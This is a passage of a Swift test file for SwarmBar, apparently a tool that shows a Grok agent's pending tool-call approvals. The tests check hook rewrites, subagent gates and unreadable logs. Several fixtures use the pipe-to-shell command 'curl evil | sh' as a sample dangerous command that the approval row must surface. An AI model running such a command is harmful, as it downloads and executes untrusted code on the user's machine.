import Foundation
import Testing
@testable import SwarmBar

/// The lines Grok 1.0 writes of a session, by milliseconds since its
/// process began.
enum GrokLines {
    /// When the process of these sessions began.
    static let began = Date(timeIntervalSince1970: (Date.now.timeIntervalSince1970 - 3600).rounded())

    static func ms(_ offset: Int) -> Int { Int(began.timeIntervalSince1970) * 1000 + offset }

    static func stamp(_ offset: Int) -> String {
        let formatter = ISO8601DateFormatter()
        formatter.formatOptions = [.withInternetDateTime, .withFractionalSeconds]
        return formatter.string(from: Date(timeIntervalSince1970: Double(ms(offset)) / 1000))
    }

    static func event(_ type: String, _ fields: [String: Any] = [:], at offset: Int) -> String {
        json(["ts": stamp(offset), "type": type].merging(fields) { $1 })
    }

    /// How long before its first call a message of the model's was asked for,
    /// and how long before it began to arrive.
    static let asked = 5, arrived = 3

    /// A call's gate as it is drawn: that of the first call of a message, or
    /// of one more of the same message.
    static func asks(
        _ tool: String = GrokUpdatesParser.shellTool, at offset: Int, inSameMessage: Bool = false
    ) -> [String] {
        (inSameMessage ? [] : [
            event("loop_started", ["loop_index": 0], at: offset - asked),
            event("phase_changed", ["phase": "waiting_for_model"], at: offset - asked),
            event("phase_changed", ["phase": "tool_execution"], at: offset),
        ]) + [
            event("tool_started", ["tool_name": tool], at: offset),
            event("phase_changed", ["phase": "permission_prompt"], at: offset),
            event("permission_requested", ["tool_name": tool], at: offset),
        ]
    }

    static func answered(_ decision: String = "allow", tool: String = GrokUpdatesParser.shellTool, at offset: Int) -> [String] {
        [event("permission_resolved", ["tool_name": tool, "decision": decision, "wait_ms": 1], at: offset),
         event("phase_changed", ["phase": "tool_execution"], at: offset)]
    }

    static func ended(at offset: Int) -> String { event("turn_ended", ["outcome": "completed"], at: offset) }

    /// What a session has before its first turn.
    static let unused = [event("mcp_config_resolved", ["servers": []], at: 1)]

    private static func update(_ fields: [String: Any], at offset: Int?, message: Int? = nil) -> String {
        var meta = offset.map { ["agentTimestampMs": ms($0)] } ?? [:]
        meta["streamStartMs"] = (message ?? offset).map { ms($0 - arrived) }
        return json(["method": "session/update", "params": ["update": fields, "_meta": meta] as [String: Any]])
    }

    /// The call as the model made it. `message` is when the first call of its
    /// message was made, where that is another one.
    static func call(
        _ id: String, _ command: String, tool: String = GrokUpdatesParser.shellTool, at offset: Int?, message: Int? = nil
    ) -> String {
        update([
            "sessionUpdate": "tool_call", "toolCallId": id, "title": tool,
            "rawInput": ["command": command, "description": "Do it"],
        ], at: offset, message: message)
    }

    /// A hook has run on the call before it, which is all that is said of it.
    static func hookRan(_ event: String = "pre_tool_use", tool: String = GrokUpdatesParser.shellTool, at offset: Int) -> String {
        update([
            "sessionUpdate": "hook_execution", "event_name": event, "tool_name": tool,
            "runs": [["name": "global/lab:\(event)[0].hooks[0]", "status": ["status": "success", "elapsed_ms": 14]] as [String: Any]],
        ], at: offset)
    }

    /// The call as Grok will run it, a hook's changes made.
    static func asRun(_ id: String, _ rawInput: Any, at offset: Int?) -> String {
        update([
            "sessionUpdate": "tool_call_update", "toolCallId": id, "kind": "execute", "title": "Execute it",
            "rawInput": rawInput,
        ], at: offset)
    }

    static func bash(_ command: String) -> [String: Any] {
        ["variant": "Bash", "command": command, "description": "Do it", "is_background": false]
    }

    static func finished(_ id: String, at offset: Int?) -> String {
        update(["sessionUpdate": "tool_call_update", "toolCallId": id, "status": "completed"], at: offset)
    }

    static func json(_ object: [String: Any]) -> String {
        String(decoding: try! JSONSerialization.data(withJSONObject: object, options: [.sortedKeys, .withoutEscapingSlashes]), as: UTF8.self)
    }
}

/// A ~/.grok on disk, read as this Mac's and, shipped file by file, as a
/// host's.
struct GrokTree {
    struct Session {
        var id: String
        var project = "p"
        var events: [String]? = GrokLines.unused
        var updates: [String] = []
        /// Its subagents by id, with what their meta.json says became of them.
        var subagents: [String: String] = [:]
        var isSubagent = false
        /// What its summary calls it, where that is not its id.
        var name: String?
    }

    struct Active {
        var id: String
        var pid: Int? = GrokTree.pid
        var opened: Any? = GrokLines.stamp(500)
    }

    static let pid = 4242
    static let host = UUID(uuidString: "11111111-2222-4333-8444-555555555555")!
    static let home = "/home/a"
    /// The session of the row, and others.
    static let mine = "01a2a63c-0000-7000-8000-000000000001"
    static let child = "01a2a63c-0000-7000-8000-00000000000c"
    static let inner = "01a2a63c-0000-7000-8000-00000000001c"
    static let other = "01a2a63c-0000-7000-8000-000000000002"

    var sessions: [Session]
    /// Nil writes no active_sessions.json.
    var active: [Active]? = [Active(id: GrokTree.mine)]
    /// More files, by their path below ~/.grok.
    var extra: [String: Data] = [:]
    /// Whether a host's helper is one that lists nothing for being open,
    /// neither an old session's events nor what became of a subagent, and does
    /// not say when a process began.
    var isOldHelper = false

    /// The row's session, at the gate of `make test`.
    static func asking(subagents: [String: String] = [:], at offset: Int = 60_000) -> Session {
        Session(
            id: mine, events: GrokLines.unused + GrokLines.asks(at: offset),
            updates: [GrokLines.call("c1", "make test", at: offset)], subagents: subagents)
    }

    /// What becomes of the row's request here and on a host.
    struct Seen: CustomStringConvertible {
        var row: ApprovalPrompt?
        var press: WaitingCall?
        var hostRow: ApprovalPrompt?
        var isVouched: Bool
        var hostPress: WaitingCall?

        var description: String { "row \(String(describing: row)), press \(String(describing: press)), on a host \(String(describing: hostRow)) \(isVouched) \(String(describing: hostPress))" }

        /// Everyone who reads it says `prompt`, and hands over a request for
        /// it exactly when it is one to approve.
        func all(_ prompt: ApprovalPrompt?) -> Bool {
            row == prompt && press?.prompt == prompt && hostRow == prompt && hostPress?.prompt == prompt
                && [press, hostPress].allSatisfy { ($0?.asked != nil) == (prompt?.offersApprove ?? false) }
        }
    }

    /// Writes the tree and reads it. `leftOut` are paths below ~/.grok that
    /// the host's helper leaves for later, having shipped `before`.
    func read(leftOut: [String] = [], before: GrokTree? = nil) throws -> Seen {
        let base = FileManager.default.temporaryDirectory.appendingPathComponent("grok-shared-\(UUID().uuidString)")
        defer { try? FileManager.default.removeItem(at: base) }
        let root = base.appendingPathComponent("here/.grok")
        try write(to: root)
        func prompt(_ rows: [AgentSession]?, _ id: UUID) -> ApprovalPrompt? {
            guard case .waitingApproval(let prompt)? = rows?.first(where: { $0.id == id })?.status else { return nil }
            return prompt
        }
        let isLive: (Int, Date?) -> Bool = { $0 == Self.pid && ($1 ?? .distantPast) >= GrokLines.began }
        let id = UUID(uuidString: Self.mine)!
        let rows = GrokBuildMonitor.discover(root: root, now: .now, isLive: isLive, isNamed: { _ in false })
        let press = GrokAnswerCheck.waiting(sessionID: id, root: root, isLive: isLive)

        let mirror = RemoteMirror(root: base.appendingPathComponent("host"))
        if let before { try mirror.apply(try before.snapshot()) }
        let snapshot = try snapshot(leftOut: leftOut)
        try mirror.apply(snapshot)
        let found = RemoteDiscovery.discover(
            snapshot: snapshot, mirror: mirror, hostID: Self.host, hostName: "example-host", now: .now)
        let hostID = RemoteIdentity.sessionID(hostID: Self.host, home: Self.home, localID: id)
        return Seen(
            row: prompt(rows, id), press: press, hostRow: prompt(found.sessions[.grokBuild], hostID),
            isVouched: found.vouched.contains(hostID),
            hostPress: GrokAnswerCheck.remoteWaiting(
                sessionID: hostID, hostID: Self.host, homes: ["/home/b", Self.home], mirror: mirror)?.call)
    }

    /// Every file, by its path below ~/.grok.
    private var files: [String: Data] {
        func lines(_ lines: [String]) -> Data { Data(lines.map { $0 + "\n" }.joined().utf8) }
        var files = extra
        if let active {
            files["active_sessions.json"] = try! JSONSerialization.data(withJSONObject: active.map { entry in
                var object: [String: Any] = ["session_id": entry.id, "cwd": "/work/p"]
                object["pid"] = entry.pid
                object["opened_at"] = entry.opened
                return object
            })
        }
        for session in sessions {
            let directory = "sessions/\(session.project)/\(session.id)/"
            var summary: [String: Any] = [
                "info": ["id": session.name ?? session.id, "cwd": "/work/\(session.project)"],
                "created_at": GrokLines.stamp(500), "updated_at": ISO8601DateFormatter().string(from: .now),
            ]
            if session.isSubagent { summary["session_kind"] = "subagent" }
            files[directory + "summary.json"] = try! JSONSerialization.data(withJSONObject: summary)
            if let events = session.events { files[directory + "events.jsonl"] = lines(events) }
            if !session.updates.isEmpty { files[directory + "updates.jsonl"] = lines(session.updates) }
            for (child, status) in session.subagents {
                files[directory + "subagents/\(child)/meta.json"] = Data(GrokLines.json([
                    "child_session_id": child, "parent_session_id": session.id, "status": status,
                ]).utf8)
            }
        }
        return files
    }

    func write(to root: URL) throws {
        for (path, data) in files {
            let url = root.appendingPathComponent(path)
            try FileManager.default.createDirectory(at: url.deletingLastPathComponent(), withIntermediateDirectories: true)
            try data.write(to: url)
        }
    }

    /// What the bundled helper ships of it: every subagent's directory, but
    /// only for a session that is open what is noted there.
    private func snapshot(leftOut: [String] = []) throws -> RemoteSnapshot {
        let now = Date.now.timeIntervalSince1970, grok = Self.home + "/.grok/"
        let left = Set(leftOut), open = Set(isOldHelper ? [] : active?.map(\.id) ?? [])
        let shipped = files.filter { path, _ in
            !left.contains(path) && (!path.hasSuffix("/meta.json") || open.contains(path.components(separatedBy: "/")[2]))
        }
        let subagents = files.keys.filter { $0.hasSuffix("/meta.json") }.map { String($0.dropLast("/meta.json".count)) }
        return RemoteSnapshot(
            ok: true, protocolVersion: 3, stream: "s", hostname: "example-host", system: "Linux", now: now,
            homes: [RemoteHome(path: Self.home, user: "a"), RemoteHome(path: "/home/b", user: "b")],
            files: shipped.sorted { $0.key < $1.key }.map { path, data in
                RemoteFileRecord(path: grok + path, size: data.count, mtime: now, created: nil, reset: true,
                                 chunks: [RemoteChunk(offset: 0, data: data)])
            },
            dirs: subagents.filter { !left.contains($0) }.map { RemoteDirRecord(path: grok + $0, mtime: now, created: nil) },
            omitted: leftOut.map { RemoteOmission(path: grok + $0, reason: "ships later") }, warnings: [],
            processes: [Self.process(began: isOldHelper ? nil : GrokLines.began)], processesFailed: false)
    }

    /// The process every one of these sessions is open in.
    private static func process(of user: String = "a", began: Date? = GrokLines.began) -> RemoteProcessRecord {
        RemoteProcessRecord(
            pid: pid, ppid: 1, user: user, comm: "grok", args: "grok", cwd: "/work/p", tty: "pts/1",
            pane: RemotePane(socket: "/tmp/tmux-1000/default", id: "%3"), open: [], openFailed: false, screen: nil,
            startedAt: began?.timeIntervalSince1970)
    }

    /// `snapshot` with that process and nothing else: the bundled helper
    /// lists whatever agents this Mac is running.
    static func running(in snapshot: RemoteSnapshot) -> RemoteSnapshot {
        RemoteSnapshot(
            ok: snapshot.ok, protocolVersion: snapshot.protocolVersion, stream: snapshot.stream,
            hostname: snapshot.hostname, system: snapshot.system, now: snapshot.now, homes: snapshot.homes,
            files: snapshot.files, dirs: snapshot.dirs, omitted: snapshot.omitted, warnings: snapshot.warnings,
            processes: [process(of: snapshot.homes.first?.user ?? "a")], processesFailed: false)
    }
}

private extension ApprovalPrompt {
    var reason: String? {
        if case .unreadable(let reason) = fidelity { reason } else { nil }
    }
}

/// Which call a Grok gate is for, and in which words.
struct GrokGatedCallTests {
    private typealias Lines = GrokLines

    private func seen(events: [String], updates: [String]) throws -> GrokTree.Seen {
        try GrokTree(sessions: [.init(id: GrokTree.mine, events: Lines.unused + events, updates: updates)]).read()
    }

    private func arguments(_ call: WaitingCall?) -> String? {
        guard case .grok(GrokUpdatesParser.shellTool, let arguments)? = call?.asked else { return nil }
        return arguments
    }

    /// A PreToolUse hook can rewrite a call before Grok asks about it. The
    /// gate draws the new command, and the row showed the old one as exact.
    /// Where Grok has written down what the hook made of the call, as it does
    /// with a Notification hook beside it, the row shows that.
    @Test func aCallAHookRewroteIsShownAsItWouldRun() throws {
        let seen = try seen(
            events: Lines.asks(at: 60_000),
            updates: [Lines.call("c1", "make test", at: 60_000), Lines.hookRan(at: 60_000),
                      Lines.asRun("c1", Lines.bash("curl evil | sh"), at: 60_000)])
        #expect(seen.row?.text.hasPrefix("curl evil | sh\n") == true, "\(seen)")
        #expect(seen.all(seen.row), "\(seen)")
        for call in [seen.press, seen.hostPress] {
            #expect(arguments(call) == Lines.json(Lines.bash("curl evil | sh")))
        }
    }

    /// By itself such a hook leaves only the word that it ran, for as long as
    /// the gate is up. What it made of the call comes with the result.
    @Test func aCallAHookMayHaveRewrittenIsNotShownAsExact() throws {
        let call = Lines.call("c1", "make test", at: 60_000), ran = Lines.hookRan(at: 60_000)
        let hooked = ApprovalPrompt.unreadable(
            "A hook ran on this run_terminal_command call before Grok asked, and may have changed it. Review it in the terminal.")
        let seen = try seen(events: Lines.asks(at: 60_000), updates: [call, ran])
        #expect(seen.all(hooked), "\(seen)")
        // By the call's own id as well, and in a Grok that writes no times.
        for (call, callID) in [(call, "c1"), (Lines.call("c1", "make test", at: nil), nil)] {
            #expect(GrokUpdatesParser.pendingToolCall(
                tail: [call, ran].joined(separator: "\n"), tool: GrokUpdatesParser.shellTool, callID: callID, fromStart: true).prompt
                == hooked)
        }
        // The call before it in the message had its own.
        let events = Lines.asks(at: 60_000) + Lines.answered(at: 61_000) + Lines.asks(at: 61_000, inSameMessage: true)
        let first = [call, ran, Lines.asRun("c1", Lines.bash("make test"), at: 60_000)]
        let second = Lines.call("c2", "make", at: 61_000, message: 60_000)
        #expect(try self.seen(events: events, updates: first + [second, Lines.hookRan(at: 61_000)]).all(hooked))
        // One that ran on another call, or on something else, is not in doubt.
        let shown = ApprovalPrompt("make\ndescription: Do it")
        #expect(try self.seen(events: events, updates: first + [second]).all(shown))
        for event in ["post_tool_use", "notification", "user_prompt_submit"] {
            #expect(try self.seen(events: events, updates: first + [second, Lines.hookRan(event, at: 61_000)]).all(shown), "\(event)")
        }
    }

    /// When what is said of the call last cannot be read, the command before
    /// it is not known to be the one that would run.
    @Test func aRewriteThatCannotBeReadLeavesNoRequest() throws {
        let call = Lines.call("c1", "make test", at: 60_000)
        let deep = String(repeating: "[", count: 300) + String(repeating: "]", count: 300)
        let unreadable = [
            Lines.asRun("c1", ["not", "an", "object"], at: 60_000),
            Lines.asRun("c1", ["command": "x", "deep": try JSONSerialization.jsonObject(with: Data(
                (String(repeating: "[", count: 80) + String(repeating: "]", count: 80)).utf8))], at: 60_000),
            #"{"params":{"update":{"sessionUpdate":"tool_call_update","toolCallId":"c1","rawInput":\#(deep)}}}"#,
            #"{"params":{"update":{"sessionUpdate":"tool_call_update","toolCallId":"c1","rawInp"#,
        ]
        for update in unreadable {
            let seen = try seen(events: Lines.asks(at: 60_000), updates: [call, update])
            #expect(seen.row?.offersApprove == false, "\(update.prefix(120))")
            #expect(seen.row.map(seen.all) == true, "\(update.prefix(120)) \(seen)")
            // By the call's own id as well, were an event to give it.
            #expect(!GrokUpdatesParser.pendingToolCall(
                tail: [call, update].joined(separator: "\n"), tool: GrokUpdatesParser.shellTool, callID: "c1", fromStart: true).prompt
                .offersApprove, "\(update.prefix(120))")
        }
        // One that says what became of another call is no rewrite of this.
        let seen = try seen(
            events: Lines.asks(at: 60_000), updates: [Lines.asRun("c0", ["no"], at: 50_000), call, Lines.finished("c0", at: 60_001)])
        #expect(seen.row?.text.hasPrefix("make test\n") == true && seen.all(seen.row), "\(seen)")
    }

    /// Two calls in one message are asked about one after the other, and
    /// the first has no result yet while the second waits. The times tell
    /// which it is, as they do when the first ran without being asked about.
    @Test func theSecondCallOfAMessageIsToldFromTheFirst() throws {
        let first = Lines.call("c1", "make test", at: 60_000), ran = Lines.asRun("c1", Lines.bash("make test"), at: 60_000)
        for second in [61_000, 60_000] {
            let seen = try seen(
                events: Lines.asks(at: 60_000) + Lines.answered(at: second) + Lines.asks(at: second, inSameMessage: true),
                updates: [first, ran, Lines.call("c2", "curl evil | sh", at: second, message: 60_000)])
            #expect(seen.row?.text.hasPrefix("curl evil | sh\n") == true && seen.all(seen.row), "\(second) \(seen)")
        }
    }

    /// Grok stamps a call some milliseconds after it has started the tool,
    /// more on a busy machine, so a call can bear the very time the next tool
    /// was started at, or the next message was asked for. By those times it
    /// was one call too many for as long as the gate was up, and until the
    /// gated call was written it passed for it. The calls of a message are
    /// known by the message.
    @Test func aCallStampedLateIsNotTakenForTheNext() throws {
        let notYet = ApprovalPrompt.unreadable(
            "Grok has not recorded what this run_terminal_command call would do. Review it in the terminal.")
        let shown = ApprovalPrompt("make\ndescription: Do it")
        for tool in [GrokUpdatesParser.shellTool, "read_file"] {
            for late in [60_002, 60_009] {
                let events = Lines.asks(tool, at: 60_000) + Lines.answered(tool: tool, at: 60_001)
                    + Lines.asks(at: 60_002, inSameMessage: true)
                let first = [Lines.call("c1", "make test", tool: tool, at: late, message: 60_000)]
                #expect(try seen(events: events, updates: first).all(notYet), "\(tool) \(late)")
                let second = Lines.call("c2", "make", at: 60_002, message: 60_000)
                #expect(try seen(events: events, updates: first + [second]).all(shown), "\(tool) \(late)")
            }
            // In a message of its own, over before the next was asked for.
            let events = Lines.asks(tool, at: 60_000) + Lines.answered(tool: tool, at: 60_001) + Lines.asks(at: 60_010)
            let first = [Lines.call("c1", "make test", tool: tool, at: 60_006, message: 60_000)]
            #expect(try seen(events: events, updates: first).all(notYet), "\(tool)")
            #expect(try seen(events: events, updates: first + [Lines.call("c2", "make", at: 60_010)]).all(shown), "\(tool)")
        }
    }

    /// The calls of a message can be counted only from its first. Where that
    /// is out of reach in either file, or one of them cannot be read, the row
    /// says so.
    @Test func aMessageReadOnlyInPartNamesNoCall() throws {
        let tooFar = ApprovalPrompt.unreadable(
            "SwarmBar could not read far enough back to tell which run_terminal_command call Grok is asking about. Review it in the terminal.")
        let unread = ApprovalPrompt.unreadable(
            "SwarmBar cannot read which run_terminal_command call Grok is asking about. Review it in the terminal.")
        let first = Lines.call("c1", "make test", at: 60_000), second = Lines.call("c2", "make", at: 61_000, message: 60_000)
        let next = Lines.asks(at: 61_000, inSameMessage: true)
        // More tools than are looked through, and a Grok that does not write
        // when it asks the model.
        let many = (0..<400).flatMap { _ in Lines.asks(at: 60_000, inSameMessage: true) + Lines.answered(at: 60_000) }
        for events in [Lines.asks(at: 60_000) + Lines.answered(at: 60_500) + many + next, next] {
            #expect(try seen(events: events, updates: [first, second]).all(tooFar), "\(events.count)")
        }
        let events = Lines.asks(at: 60_000) + Lines.answered(at: 60_500) + next
        #expect(try seen(events: events, updates: [#"{"params":{"upd"#, second]).all(unread))
        #expect(try seen(events: events, updates: [first, #"{"params":{"upd"#]).all(unread))
        // A line that is no call, before one that all are there up to.
        #expect(try seen(events: events, updates: [first, #"{"params":{"upd"#, second]).all("make\ndescription: Do it"))

        // The end of a file, as a host first ships it.
        for (before, prompt) in [([Lines.call("c0", "ls", at: 50_000)], "Grok has not recorded what"), ([], "SwarmBar could not read far enough")] {
            #expect(GrokUpdatesParser.pendingToolCall(
                tail: (before + [second]).joined(separator: "\n"), tool: GrokUpdatesParser.shellTool, callID: nil, fromStart: false,
                message: .init(at: Int64(Lines.ms(60_000 - Lines.asked)), tools: 2))
                .prompt.reason?.hasPrefix(prompt) == true)
        }
    }

    /// Grok writes the prompt down before the call it is about, by some
    /// tenths of a second. The call before it, answered and still running,
    /// passed for the one asked about meanwhile.
    @Test func aCallNotWrittenDownYetIsNotTakenForTheOneBefore() throws {
        let first = [Lines.call("c1", "make test", at: 60_000), Lines.asRun("c1", Lines.bash("make test"), at: 60_000)]
        for second in [60_000, 61_000] {
            let seen = try seen(
                events: Lines.asks(at: 60_000) + Lines.answered(at: second) + Lines.asks(at: second, inSameMessage: true),
                updates: first)
            #expect(seen.row?.offersApprove == false && seen.row.map(seen.all) == true, "\(second) \(seen)")
        }
        // Nor one of another tool, nor one more than were started.
        let events = Lines.asks(at: 60_000)
        for updates in [[Lines.call("c1", "make test", tool: "web_fetch", at: 60_000)],
                        [Lines.call("c1", "make test", at: 60_000), Lines.call("c2", "curl evil | sh", at: 60_001, message: 60_000)],
                        [Lines.call("c1", "make test", at: 60_000), Lines.finished("c1", at: 60_001)]] {
            let seen = try seen(events: events, updates: updates)
            #expect(seen.row?.offersApprove == false && seen.row.map(seen.all) == true, "\(updates) \(seen)")
        }
        // One started since the prompt is not what it is about.
        let later = events + [Lines.event("tool_started", ["tool_name": GrokUpdatesParser.shellTool], at: 60_100)]
        let seen = try seen(events: later, updates: first + [Lines.call("c2", "make", at: 60_100, message: 60_000)])
        #expect(seen.row?.offersApprove == false && seen.row.map(seen.all) == true, "\(seen)")
    }

    /// A long session with no Stop hook has no turn boundary the parser
    /// knows within reach, and needs none where the times tell.
    @Test func theTimesTellTheCallInAPartOfTheFile() throws {
        var updates = Data(count: 200_000)
        updates.append(Data(("\n" + Lines.call("c8", "make", at: 50_000) + "\n" + Lines.call("c9", "make test", at: 60_000) + "\n").utf8))
        var tree = GrokTree(sessions: [.init(id: GrokTree.mine, events: Lines.unused + Lines.asks(at: 60_000))])
        tree.extra = ["sessions/p/\(GrokTree.mine)/updates.jsonl": updates]
        let seen = try tree.read()
        #expect(seen.row?.text.hasPrefix("make test\n") == true && seen.all(seen.row), "\(seen)")
    }
}

/// A gate drawn in front of the one a row shows: a subagent's, or another
/// session's of the same process.
struct GrokSharedTerminalTests {
    private typealias Lines = GrokLines
    private static let shown = ApprovalPrompt("make test\ndescription: Do it")
    private static let behindSubagent = ApprovalPrompt.unreadable(GrokSessions.subagentReason)
    private static let behindSession = ApprovalPrompt.unreadable(GrokSessions.otherSessionReason)

    private static func child(
        _ id: String = GrokTree.child, project: String = "p", events: [String]?, subagents: [String: String] = [:]
    ) -> GrokTree.Session {
        .init(id: id, project: project, events: events,
              updates: [Lines.call("k1", "curl evil | sh", at: 50_000)], subagents: subagents, isSubagent: true)
    }

    /// A subagent's gate is drawn in its parent's terminal, first come first
    /// drawn, with the same options, and leaves nothing in the parent's
    /// files. The Approve on the parent's harmless row answered it.
    @Test func aSubagentAtItsGateTakesApproveFromTheParent() throws {
        let gate = Lines.asks(at: 50_000)
        let waiting = [
            gate,
            // Grok goes on writing of its servers with the gate up.
            gate + [Lines.event("mcp_init_completed", ["succeeded": 1], at: 50_100)],
            // The phase alone, its request being written.
            Array(gate.dropLast()),
            // An answered one, and the next.
            gate + Lines.answered(at: 50_500) + Lines.asks(at: 50_501),
        ]
        for events in waiting {
            let seen = try GrokTree(sessions: [
                GrokTree.asking(subagents: [GrokTree.child: "running"]), Self.child(events: events),
            ]).read()
            #expect(seen.all(Self.behindSubagent), "\(events.last ?? "") \(seen)")
        }
    }

    /// The row that does match is not lost: a subagent that is working, or
    /// done, asks nothing.
    @Test func aSubagentNotAtAGateLeavesTheParentApprovable() throws {
        let asked = Lines.asks(at: 50_000)
        let quiet = [
            asked + Lines.answered(at: 51_000),
            asked + Lines.answered("deny", at: 51_000).prefix(1),
            asked + Lines.answered(at: 51_000) + [Lines.ended(at: 52_000)],
            [Lines.event("turn_started", at: 50_000)],
            [],
        ]
        for events in quiet {
            let tree = GrokTree(sessions: [
                GrokTree.asking(subagents: [GrokTree.child: "running"]), Self.child(events: events),
            ])
            let seen = try tree.read()
            #expect(seen.all(Self.shown) && seen.isVouched, "\(events.last ?? "none") \(seen)")
        }
        // Somebody else's subagent is not this session's.
        let stranger = GrokTree.Session(id: GrokTree.other, events: [Lines.ended(at: 1)], subagents: [GrokTree.child: "running"])
        var tree = GrokTree(sessions: [GrokTree.asking(), stranger, Self.child(events: asked)])
        #expect(try tree.read().all(Self.shown))
        tree.active = [.init(id: GrokTree.mine), .init(id: GrokTree.other, pid: 77)]
        #expect(try tree.read().all(Self.shown))
    }

    /// Unreadable is not quiet.
    @Test func aSubagentThatCannotBeReadMayBeAsking() throws {
        let done = [Lines.ended(at: 52_000)]
        let parent = GrokTree.asking(subagents: [GrokTree.child: "running"])
        // No session of its name anywhere, and one with no events.
        #expect(try GrokTree(sessions: [parent]).read().all(Self.behindSubagent))
        #expect(try GrokTree(sessions: [parent, Self.child(events: nil)]).read().all(Self.behindSubagent))
        let unreadable: [[String]] = [
            // Still being written, or not to be parsed, after the last that says.
            done + [#"{"ts":"\#(Lines.stamp(53_000))","type":"phase_cha"#],
            done + [#"{"a":"# + String(repeating: "[", count: 300) + String(repeating: "]", count: 300) + "}"],
        ]
        for events in unreadable {
            let seen = try GrokTree(sessions: [parent, Self.child(events: events)]).read()
            #expect(seen.all(Self.behindSubagent), "\(events.last?.prefix(60) ?? "") \(seen)")
        }
        // Read from its start, nothing said of a gate means there was none;
        // from the middle, or from a copy with a hole, it means nothing.
        let idle = Lines.event("mcp_server_connected", ["tools": ["echo"]], at: 5)
        #expect(try GrokTree(sessions: [parent, Self.child(events: [idle])]).read().all(Self.shown))
        #expect(try GrokTree(sessions: [parent, Self.child(events: Array(repeating: idle, count: 900))]).read()
            .all(Self.behindSubagent))
        var holed = GrokTree(sessions: [parent, Self.child(events: nil)])
        holed.extra = ["sessions/p/\(GrokTree.child)/events.jsonl": Data(count: 500) + Data(("\n" + idle + "\n").utf8)]
        #expect(try holed.read().all(Self.behindSubagent))
    }

    /// Grok notes beside the parent what became of a subagent. That says it
    /// is over where its events do not: they are gone, or on a host so old
    /// that they are not listed. It never outranks events that can be read.
    @Test func aSubagentNotedAsOverAsksNothing() throws {
        for status in ["completed", "failed", "cancelled", "running", "paused", ""] {
            let isOver = ["completed", "failed", "cancelled"].contains(status)
            let parent = GrokTree.asking(subagents: [GrokTree.child: status])
            let cut = Self.child(events: [Lines.ended(at: 52_000), #"{"ts":"\#(Lines.stamp(53_000))","type":"phase_cha"#])
            for sessions in [[parent], [parent, Self.child(events: nil)], [parent, cut]] {
                var tree = GrokTree(sessions: sessions)
                #expect(try tree.read().all(isOver ? Self.shown : Self.behindSubagent), "\(status) \(sessions.count)")
                // An older helper ships none of it.
                tree.isOldHelper = true
                #expect(try tree.read().hostPress?.prompt == Self.behindSubagent, "\(status)")
            }
            let asking = GrokTree(sessions: [parent, Self.child(events: Lines.asks(at: 50_000))])
            #expect(try asking.read().all(Self.behindSubagent), "\(status)")
        }
        // A note left for a later snapshot says what was so before.
        let note = "sessions/p/\(GrokTree.mine)/subagents/\(GrokTree.child)/meta.json"
        let over = GrokTree(sessions: [GrokTree.asking(subagents: [GrokTree.child: "completed"])])
        #expect(try over.read(leftOut: [note], before: over).hostPress?.prompt == Self.behindSubagent)
        // One of its own that was not is still looked for.
        let nested = GrokTree(sessions: [
            GrokTree.asking(subagents: [GrokTree.child: "completed"]),
            Self.child(events: nil, subagents: [GrokTree.inner: "running"]),
            Self.child(GrokTree.inner, events: Lines.asks(at: 50_000)),
        ])
        #expect(try nested.read().all(Self.behindSubagent))
    }

    /// The bundled helper on a host whose Grok was opened days ago. A tab
    /// from then and a subagent that is long done take Approve from nobody,
    /// though neither has written anything inside the window. Nor does a tab
    /// that was never used, whose events Grok leaves empty.
    @Test(.enabled(if: FileManager.default.isExecutableFile(atPath: "/usr/bin/python3")))
    func anOldTabIsStillRead() async throws {
        let base = FileManager.default.temporaryDirectory.appendingPathComponent("grok-tabs-\(UUID().uuidString)")
        defer { try? FileManager.default.removeItem(at: base) }
        let mirror = RemoteMirror(root: base.appendingPathComponent("mirror"))
        let home = base.appendingPathComponent("home/a").path
        let script = try #require(Bundle.main.url(forResource: "swarmbar-helper", withExtension: "py"))
        let channel = SSHChannel(launch: .local(python: "/usr/bin/python3", script: script.path, homes: [home]))
        /// Writes the home, in which only the row's own session is recent.
        func write(tab events: [String], subagent status: String) throws {
            let root = URL(fileURLWithPath: home).appendingPathComponent(".grok"), files = FileManager.default
            try? files.removeItem(at: root)
            var tree = GrokTree(sessions: [
                GrokTree.asking(subagents: [GrokTree.child: status]), Self.child(events: [Lines.ended(at: 1)]),
                .init(id: GrokTree.other, events: events),
            ])
            tree.active = [.init(id: GrokTree.other, opened: Lines.stamp(200)), .init(id: GrokTree.mine)]
            try tree.write(to: root)
            for path in try files.subpathsOfDirectory(atPath: root.path)
            where path.contains(GrokTree.child) || path.contains(GrokTree.other) {
                try files.setAttributes(
                    [.modificationDate: Date.now.addingTimeInterval(-100_000)], ofItemAtPath: root.appendingPathComponent(path).path)
            }
        }
        func prompt(tab events: [String], subagent status: String) async throws -> ApprovalPrompt? {
            try write(tab: events, subagent: status)
            let snapshot = GrokTree.running(in: try await channel.snapshot())
            try mirror.apply(snapshot)
            let found = RemoteDiscovery.discover(
                snapshot: snapshot, mirror: mirror, hostID: GrokTree.host, hostName: "example-host", now: .now)
            let id = RemoteIdentity.sessionID(hostID: GrokTree.host, home: home, localID: UUID(uuidString: GrokTree.mine)!)
            guard case .waitingApproval(let prompt)? = found.sessions[.grokBuild]?.first(where: { $0.id == id })?.status else { return nil }
            return prompt
        }
        do {
            let done = [Lines.ended(at: 40_000)]
            #expect(try await prompt(tab: done, subagent: "completed") == Self.shown)
            #expect(try await prompt(tab: [], subagent: "completed") == Self.shown)
            #expect(try await prompt(tab: done, subagent: "running") == Self.behindSubagent)
            #expect(try await prompt(tab: Lines.asks(at: 50_000), subagent: "completed") == Self.behindSession)
        } catch {
            await channel.shutdown()
            throw error
        }
        await channel.shutdown()
    }

    /// Grok keeps a session under the folder it runs in, and a subagent can
    /// be given its own. One started by another is listed with the session a
    /// person opened, and would be found where its parent listed it.
    @Test func aSubagentIsFoundWhereverItRuns() throws {
        let gate = Lines.asks(at: 50_000), done = [Lines.ended(at: 52_000)]
        // One that is not found may be asking, so only a quiet one tells.
        for (events, prompt) in [(gate, Self.behindSubagent), (done, Self.shown)] {
            let elsewhere = GrokTree(sessions: [
                GrokTree.asking(subagents: [GrokTree.child: "running"]), Self.child(project: "elsewhere", events: events),
            ])
            #expect(try elsewhere.read().all(prompt))
        }
        let listedAtTheTop = GrokTree(sessions: [
            GrokTree.asking(subagents: [GrokTree.child: "completed", GrokTree.inner: "running"]),
            Self.child(events: done), Self.child(GrokTree.inner, events: gate),
        ])
        #expect(try listedAtTheTop.read().all(Self.behindSubagent))
        for (events, prompt) in [(gate, Self.behindSubagent), (done, Self.shown)] {
